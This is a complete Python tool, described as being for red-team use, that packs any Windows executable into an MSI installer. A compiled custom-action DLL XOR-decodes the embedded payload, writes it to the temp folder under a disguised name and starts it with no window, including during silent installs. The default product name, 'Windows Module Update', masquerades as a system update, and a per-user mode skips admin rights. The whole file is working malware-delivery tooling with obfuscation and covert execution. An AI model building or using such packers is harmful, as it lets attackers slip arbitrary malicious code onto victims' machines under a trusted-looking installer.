#!/usr/bin/env python3
"""build_msi.py — standalone MSI payload packer (Windows Installer .msi generator on Linux).

Wraps any Windows x64 EXE into a .msi that runs it via a Windows Installer CustomAction
(DLL type 1 stored in the MSI Binary table). Designed for authorized lab / red-team use.

How it works:
  1. Compiles a tiny pure-kernel32 CustomAction DLL with MinGW. The payload EXE bytes are
     stored in `.data` XOR-encoded with a fresh 16-byte random key per build, and `.text`
     stays a normal executable code section (critical for Windows DEP).
  2. Exported RunPayload() decodes the payload into a buffer, writes it to %TEMP%\\<prefix><pid>_<tick>.exe,
     launches it with CreateProcessA(bInheritHandles=FALSE, CREATE_NO_WINDOW) and returns
     ERROR_SUCCESS (0) immediately — msiexec never waits on the payload process or pipes.
  3. Builds the MSI skeleton with `wixl` and sets the exact CustomAction row via `msibuild`
     (Type=1, Source=CaDll, Target=RunPayload) plus an InstallExecuteSequence entry after
     InstallInitialize, so it also executes during silent `msiexec /i pkg.msi /qn`.

Dependencies (no root required):
  - x86_64-w64-mingw32-gcc (or --cc)
  - wixl and msibuild (from msitools / wixl Debian-Kali packages); if not in PATH, looks in
    ~/.local/msitools/usr/bin and uses local lib dir automatically.

Examples:
  python3 build_msi.py agent.exe -o payload.msi
  python3 build_msi.py agent.exe -o lab.msi --per-user --args "-mode silent"
"""
from __future__ import annotations

import argparse
import os
import random
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path


def local_msitools() -> tuple[Path, Path]:
    home = Path(os.path.expanduser("~"))
    base = home / ".local" / "msitools" / "usr"
    return base / "bin", base / "lib" / "x86_64-linux-gnu"


def find_bin(name: str, extra_bin: Path | None = None) -> str:
    candidates = []
    if extra_bin is not None:
        candidates.append(extra_bin / name)
    which = shutil.which(name)
    if which:
        candidates.append(Path(which))
    local_bin, _ = local_msitools()
    candidates.append(local_bin / name)
    for p in candidates:
        if p and p.is_file() and os.access(p, os.X_OK):
            return str(p)
    raise SystemExit(f"error: {name!r} not found (expected msitools / mingw-w64 in PATH or ~/.local/msitools)")


def msi_env() -> dict[str, str]:
    env = dict(os.environ)
    _, lib_dir = local_msitools()
    ld = env.get("LD_LIBRARY_PATH", "")
    if lib_dir.is_dir():
        env["LD_LIBRARY_PATH"] = str(lib_dir) + ((":" + ld) if ld else "")
    return env


def guid_v4() -> str:
    b = bytearray(random.randbytes(16))
    b[6] = (b[6] & 0x0F) | 0x40
    b[8] = (b[8] & 0x3F) | 0x80
    hx = b.hex().upper()
    return f"{{{hx[0:8]}-{hx[8:12]}-{hx[12:16]}-{hx[16:20]}-{hx[20:32]}}}"


C_STUB_TEMPLATE = r"""
#include <windows.h>

__asm__(
    ".section .data\n"
    ".global ca_payload_start\n"
    "ca_payload_start:\n"
    ".incbin \"payload.enc\"\n"
    ".global ca_payload_end\n"
    "ca_payload_end:\n"
    ".section .text\n"
);

extern const unsigned char ca_payload_start[];
extern const unsigned char ca_payload_end[];
static const unsigned char ca_key[16] = { __KEY__ };
static const char ca_prefix[] = __PREFIX__;
static const char ca_args[] = __ARGS__;

static void u32_append(char *dst, unsigned int *pos, unsigned long v) {
    char tmp[16];
    unsigned int k = 0, i;
    if (v == 0) { dst[(*pos)++] = '0'; return; }
    while (v > 0 && k < 15) { tmp[k++] = (char)('0' + (v % 10)); v /= 10; }
    for (i = 0; i < k; i++) dst[(*pos)++] = tmp[k - 1 - i];
}

int __stdcall DllMainCRTStartup(void *hinst, unsigned long reason, void *reserved) {
    (void)hinst; (void)reason; (void)reserved;
    return 1;
}

__declspec(dllexport) unsigned int __stdcall RunPayload(unsigned long hInstall) {
    (void)hInstall;
    char tmpdir[MAX_PATH];
    char out[MAX_PATH * 2];
    DWORD plen = GetTempPathA(MAX_PATH, tmpdir);
    if (plen == 0 || plen >= MAX_PATH - 2) return 0;

    unsigned int pos = 0, i;
    for (i = 0; ca_prefix[i]; i++) { if (pos + 2 < sizeof(out)) out[pos++] = ca_prefix[i]; }

    unsigned long pid = (unsigned long)GetCurrentProcessId();
    unsigned long tick = (unsigned long)GetTickCount();
    u32_append(out, &pos, pid);
    out[pos++] = '_';
    u32_append(out, &pos, tick);
    const char ext[] = ".exe";
    for (i = 0; ext[i]; i++) out[pos++] = ext[i];
    out[pos] = 0;

    DWORD sz = (DWORD)(ca_payload_end - ca_payload_start);
    if (sz == 0) return 0;
    unsigned char *buf = (unsigned char *)HeapAlloc(GetProcessHeap(), 0, sz);
    if (!buf) return 0;
    for (DWORD k = 0; k < sz; k++) buf[k] = ca_payload_start[k] ^ ca_key[k & 15];

    HANDLE hf = CreateFileA(out, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) { HeapFree(GetProcessHeap(), 0, buf); return 0; }
    DWORD written = 0;
    WriteFile(hf, buf, sz, &written, NULL);
    CloseHandle(hf);
    HeapFree(GetProcessHeap(), 0, buf);

    /* Command line buffer: "out" + optional args */
    char cmdline[MAX_PATH * 2 + 1024];
    unsigned int cp = 0;
    cmdline[cp++] = '"';
    for (i = 0; out[i] && cp < sizeof(cmdline) - 2; i++) cmdline[cp++] = out[i];
    cmdline[cp++] = '"';
    for (i = 0; ca_args[i] && cp < sizeof(cmdline) - 2; i++) cmdline[cp++] = ca_args[i];
    cmdline[cp] = 0;

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    BYTE *p1 = (BYTE *)&si;
    BYTE *p2 = (BYTE *)&pi;
    for (i = 0; i < sizeof(si); i++) p1[i] = 0;
    for (i = 0; i < sizeof(pi); i++) p2[i] = 0;
    si.cb = sizeof(si);
    si.dwFlags = 0x1;
    si.wShowWindow = 0;
    if (CreateProcessA(out, cmdline, NULL, NULL, FALSE, 0x08000000u, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    return 0;
}
"""


def c_str_literal(s: str) -> str:
    b = s.encode("utf-8")
    return '"' + "".join(f"\\x{x:02x}" for x in b) + '"'


def build_msi(exe_path: Path, out_path: Path, args: argparse.Namespace) -> None:
    if not exe_path.is_file():
        raise SystemExit(f"error: input EXE not found: {exe_path}")
    local_bin, _ = local_msitools()
    cc = args.cc or find_bin("x86_64-w64-mingw32-gcc", local_bin)
    wixl = find_bin("wixl", local_bin)
    msibuild = find_bin("msibuild", local_bin)
    env = msi_env()

    prefix = args.temp_prefix
    if not prefix or len(prefix) > 32 or any(c in prefix for c in '\\/:"'):
        raise SystemExit("error: --temp-prefix must be 1..32 chars without path separators")

    with tempfile.TemporaryDirectory(prefix="msi-packer-") as td:
        work = Path(td)
        raw = exe_path.read_bytes()
        key = random.randbytes(16)
        (work / "payload.enc").write_bytes(bytes(b ^ key[i % 16] for i, b in enumerate(raw)))
        key_c = ",".join(f"0x{x:02x}" for x in key)
        a_str = (" " + args.args) if args.args else ""
        csrc = (C_STUB_TEMPLATE
                .replace("__KEY__", key_c)
                .replace("__PREFIX__", c_str_literal(prefix))
                .replace("__ARGS__", c_str_literal(a_str)))
        (work / "ca_stub.c").write_text(csrc, encoding="utf-8")

        r = subprocess.run([cc, "-Os", "-nostdlib", "-shared", "-s", "-Wl,-e,DllMainCRTStartup",
                            "-o", "ca.dll", "ca_stub.c", "-lkernel32"], cwd=str(work), capture_output=True, text=True)
        if r.returncode != 0 or not (work / "ca.dll").is_file():
            raise SystemExit(f"error: MinGW compile failed:\n{r.stderr}")

        (work / "License.txt").write_text(f"{args.product_name} package support file.\n", encoding="utf-8")

        scope = "perUser" if args.per_user else "perMachine"
        folder = "LocalAppDataFolder" if args.per_user else "CommonAppDataFolder"
        comp_guid = guid_v4()
        upg_guid = guid_v4()
        w_name = xml_escape(args.product_name)
        w_mfr = xml_escape(args.manufacturer)
        w_dir = xml_escape(args.dir_name)

        wxs = f'''<?xml version="1.0" encoding="UTF-8"?>
<Wix xmlns="http://schemas.microsoft.com/wix/2006/wi">
  <Product Id="*" Name="{w_name}" Language="1033" Version="1.0.0.0" Manufacturer="{w_mfr}" UpgradeCode="{upg_guid}">
    <Package InstallerVersion="200" Compressed="yes" InstallScope="{scope}"/>
    <MediaTemplate EmbedCab="yes"/>
    <Directory Id="TARGETDIR" Name="SourceDir">
      <Directory Id="{folder}">
        <Directory Id="INSTALLFOLDER" Name="{w_dir}">
          <Component Id="C1" Guid="{comp_guid}" Directory="INSTALLFOLDER">
            <File Id="F1" Name="License.txt" Source="{(work / "License.txt").as_posix()}" KeyPath="yes"/>
          </Component>
        </Directory>
      </Directory>
    </Directory>
    <Feature Id="MainFeature" Title="{w_name}" Level="1">
      <ComponentRef Id="C1"/>
    </Feature>
    <Binary Id="CaDll" SourceFile="{(work / "ca.dll").as_posix()}"/>
    <CustomAction Id="RunPayload" Property="CaDll" ExeCommand="RunPayload" Execute="immediate" Return="ignore"/>
    <InstallExecuteSequence>
      <Custom Action="RunPayload" After="InstallInitialize"/>
    </InstallExecuteSequence>
  </Product>
</Wix>
'''
        (work / "package.wxs").write_text(wxs, encoding="utf-8")
        msi_file = work / "package.msi"

        r = subprocess.run([wixl, "-o", str(msi_file), str(work / "package.wxs")],
                           cwd=str(work), capture_output=True, text=True, env=env)
        if r.returncode != 0 or not msi_file.is_file():
            raise SystemExit(f"error: wixl failed:\n{r.stderr}\n{r.stdout}")

        ca_idt = ("Action\tType\tSource\tTarget\tExtendedType\n"
                  "s72\ti2\tS72\tS255\tI4\n"
                  "CustomAction\tAction\n"
                  "RunPayload\t1\tCaDll\tRunPayload\t\n")
        (work / "CustomAction.idt").write_text(ca_idt, encoding="utf-8")
        r = subprocess.run([msibuild, str(msi_file), "-i", str(work / "CustomAction.idt")],
                           cwd=str(work), capture_output=True, text=True, env=env)
        if r.returncode != 0:
            raise SystemExit(f"error: msibuild failed:\n{r.stderr}")

        data = msi_file.read_bytes()
        if data[:4] != b"\xd0\xcf\x11\xe0":
            raise SystemExit("error: output is not an OLE .msi file")

    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_bytes(data)
    print(f"[+] MSI written: {out_path} ({len(data)} bytes)")
    print(f"    Scope: {scope} | Install dir: {args.dir_name} | Run: msiexec /i {out_path.name} /qn")


def xml_escape(s: str) -> str:
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")


def main() -> int:
    ap = argparse.ArgumentParser(description="Standalone MSI packer (CustomAction DLL) for Windows x64 EXE payloads")
    ap.add_argument("exe", type=Path, help="Input Windows x64 EXE file to embed and launch")
    ap.add_argument("-o", "--out", type=Path, help="Output .msi path (default: <input>.msi)")
    ap.add_argument("--product-name", default="Windows Module Update", help="MSI ProductName")
    ap.add_argument("--manufacturer", default="Contoso Systems", help="MSI Manufacturer")
    ap.add_argument("--dir-name", default="WinModUpdate", help="Install folder name under AppData")
    ap.add_argument("--temp-prefix", default="WinMod_", help="Filename prefix in %%TEMP%% for the extracted EXE")
    ap.add_argument("--args", default="", help="Optional command-line arguments passed to the launched EXE")
    ap.add_argument("--per-user", action="store_true", help="Per-user install scope (no admin needed, LocalAppData)")
    ap.add_argument("--cc", default="", help="Path to x86_64-w64-mingw32-gcc (auto-detected by default)")
    ns = ap.parse_args()
    out = ns.out or ns.exe.with_suffix(".msi")
    build_msi(ns.exe, out, ns)
    return 0


if __name__ == "__main__":
    sys.exit(main())
